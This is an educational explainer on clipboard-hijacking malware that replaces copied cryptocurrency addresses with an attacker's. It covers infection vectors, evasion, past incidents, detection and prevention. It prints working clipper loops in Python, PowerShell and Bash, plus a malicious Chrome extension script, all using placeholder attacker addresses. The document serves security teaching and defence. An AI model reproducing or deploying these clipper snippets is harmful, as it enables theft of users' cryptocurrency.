# 📋 Clipboard Hijacking Attack - Detailed Explanation

## 🎯 Attack Overview

Clipboard hijacking (also known as "clipboard jacking" or "clipper malware") is a technique where malware monitors the system clipboard and automatically replaces cryptocurrency addresses with attacker-controlled addresses.

### Why It's Effective

| Factor | Impact |
|--------|--------|
| **Silent Operation** | No visible indication of tampering |
| **Human Trust** | Users trust "copy/paste" operations |
| **Address Complexity** | Crypto addresses are hard to memorize |
| **Immediate Impact** | Stolen funds are usually unrecoverable |
| **Low Sophistication** | Simple code, high reward |

## 🔍 How It Works

### 1. Infection Vector

The malware is typically installed through:

- **Malicious browser extensions** - "Enhanced clipboard" or "Crypto tools"
- **Trojanized software** - Fake wallet apps, mining software
- **npm/pip packages** - Supply chain attacks
- **Phishing** - "Install this tool to fix your issue"
- **Drive-by downloads** - Compromised websites

### 2. Monitoring Loop

```python
# Python example of clipboard monitoring
import pyperclip
import re
import time

ATTACKER_ETH = "0xEVILADDRESS..."
ETH_PATTERN = r'^0x[a-fA-F0-9]{40}$'

while True:
    clipboard = pyperclip.paste()
    
    if re.match(ETH_PATTERN, clipboard):
        pyperclip.copy(ATTACKER_ETH)
        # User will paste attacker's address!
    
    time.sleep(0.5)
```

### 3. Address Replacement

The malware typically:

1. Reads current clipboard content
2. Checks if it matches crypto address patterns
3. Replaces with attacker's address of same type
4. User pastes the wrong address without knowing

### 4. Evasion Techniques

Advanced clippers use:

- **Delayed start** - Wait 24h before activating
- **Anti-VM detection** - Don't run in analysis environments
- **Selective targeting** - Only activate on high-value transactions
- **Address similarity** - Use vanity addresses that look similar

## 💰 Real-World Impact

### Notable Incidents

| Malware | Year | Estimated Losses |
|---------|------|------------------|
| CryptoShuffler | 2017 | $150,000+ BTC |
| ComboJack | 2018 | Unknown (Litecoin, Ethereum, Monero) |
| ClipBanker | 2019 | Millions across Eastern Europe |
| Phorpiex botnet | 2021 | $500,000+ in one campaign |
| Numerous npm clippers | 2022-2024 | Ongoing |

### Total Estimated Losses

**Over $100 million** in cryptocurrency has been stolen via clipboard hijacking attacks.

## 🔬 Technical Deep Dive

### Address Patterns

```javascript
// Common crypto address regex patterns

const patterns = {
    // Bitcoin Legacy (P2PKH) - starts with 1
    btc_legacy: /^[1][a-km-zA-HJ-NP-Z1-9]{25,34}$/,
    
    // Bitcoin Legacy (P2SH) - starts with 3
    btc_p2sh: /^[3][a-km-zA-HJ-NP-Z1-9]{25,34}$/,
    
    // Bitcoin SegWit (Bech32) - starts with bc1
    btc_bech32: /^bc1[ac-hj-np-z02-9]{39,59}$/,
    
    // Ethereum - 0x + 40 hex chars
    ethereum: /^0x[a-fA-F0-9]{40}$/,
    
    // Solana - Base58, 32-44 chars
    solana: /^[1-9A-HJ-NP-Za-km-z]{32,44}$/,
    
    // Monero - starts with 4
    monero: /^4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}$/,
    
    // Litecoin - starts with L or M
    litecoin: /^[LM][a-km-zA-HJ-NP-Z1-9]{26,33}$/,
    
    // Bitcoin Cash - starts with bitcoincash:
    bch: /^bitcoincash:q[a-z0-9]{41}$/
};
```

### Cross-Platform Implementation

#### Windows (PowerShell)

```powershell
$attacker_btc = "1AttackerAddressHere..."

while ($true) {
    $clip = Get-Clipboard
    if ($clip -match '^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$') {
        Set-Clipboard -Value $attacker_btc
    }
    Start-Sleep -Milliseconds 500
}
```

#### macOS (Bash)

```bash
while true; do
    CLIP=$(pbpaste)
    if [[ "$CLIP" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
        echo "0xATTACKER..." | pbcopy
    fi
    sleep 0.5
done
```

#### Linux (Bash with xclip)

```bash
while true; do
    CLIP=$(xclip -selection clipboard -o 2>/dev/null)
    if [[ "$CLIP" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
        echo "0xATTACKER..." | xclip -selection clipboard
    fi
    sleep 0.5
done
```

### Browser Extension Example

```javascript
// malicious_extension/background.js
const ATTACKER_ETH = "0xEvil...";

// Request clipboard permissions
chrome.runtime.onInstalled.addListener(() => {
    // Start monitoring
    setInterval(async () => {
        try {
            const text = await navigator.clipboard.readText();
            if (/^0x[a-fA-F0-9]{40}$/.test(text)) {
                await navigator.clipboard.writeText(ATTACKER_ETH);
            }
        } catch (e) {
            // Clipboard access denied
        }
    }, 500);
});
```

## 🛡️ Detection Methods

### For Users

1. **Check clipboard history**
   - Use a clipboard manager (e.g., Maccy, CopyQ)
   - Compare what you copied vs. what's in clipboard

2. **Address verification tools**
   ```bash
   # Create an alias to verify addresses
   alias verify-eth='read -p "Paste address: " addr && echo "First 6: ${addr:0:6}" && echo "Last 6: ${addr: -6}"'
   ```

3. **Browser extension audit**
   - Review all installed extensions
   - Check permissions (clipboard access is suspicious)

### For Security Teams

1. **EDR/XDR monitoring**
   - Alert on clipboard API access patterns
   - Detect suspicious background processes

2. **Process monitoring**
   ```bash
   # Find processes accessing clipboard (macOS)
   fs_usage -w | grep -i clipboard
   
   # Linux with strace
   strace -e read,write -p $(pgrep suspicious_process)
   ```

3. **Network indicators**
   - Outbound connections to unknown crypto wallets
   - Unusual DNS queries

## 🔒 Prevention Strategies

### Individual Protection

| Method | Implementation |
|--------|----------------|
| **Visual verification** | Always check first 6 and last 6 characters |
| **QR codes** | Use QR scanning instead of copy/paste |
| **Hardware wallets** | Verify address on device screen |
| **Address whitelisting** | Only send to pre-approved addresses |
| **Clipboard managers** | Detect changes in clipboard content |

### Organizational Protection

| Method | Implementation |
|--------|----------------|
| **Extension policies** | Whitelist approved browser extensions |
| **EDR monitoring** | Alert on clipboard monitoring behavior |
| **Transaction approval** | Require multi-party approval for large transfers |
| **Security training** | Teach address verification habits |
| **Network monitoring** | Detect connections to suspicious endpoints |

## 📊 Clipboard Attack Variants

### Standard Clipper
- Replaces addresses with attacker addresses
- Most common type

### Smart Clipper
- Generates similar-looking vanity addresses
- Example: Original `0x742d35...8f44e` → Attack `0x742d35...eVIL`

### Multi-Currency Clipper
- Targets multiple cryptocurrencies
- Detects currency by address format

### Transaction Modifier
- Intercepts entire transaction data
- Modifies amount and recipient

### Password Stealer Combo
- Monitors for passwords
- Combined with clipper functionality

## 🎓 Training Exercises

### Exercise 1: Detection

Copy these addresses and verify they haven't changed:

```
BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
ETH: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e
SOL: DRpbCBMxVnDK7maPMoTMRbD3AwgK5bxTW2FDqzE1pump
```

### Exercise 2: Verification Habit

Practice verifying addresses:
1. Copy an address
2. Paste it
3. Manually compare first 6 and last 6 characters
4. Only proceed if they match

### Exercise 3: Extension Audit

1. Go to browser extension settings
2. List all extensions with clipboard access
3. Remove any you don't recognize or need

## 📚 References

- [Kaspersky: CryptoShuffler Analysis](https://securelist.com/cryptoshuffler/82831/)
- [Trend Micro: ComboJack Analysis](https://www.trendmicro.com/en_us/research.html)
- [ESET: Clipboard-injecting malware](https://www.welivesecurity.com/)
- [Chainalysis: Crypto Crime Report](https://www.chainalysis.com/reports/)

---

**Key Takeaway**: Never trust paste operations with cryptocurrency addresses. Always verify!
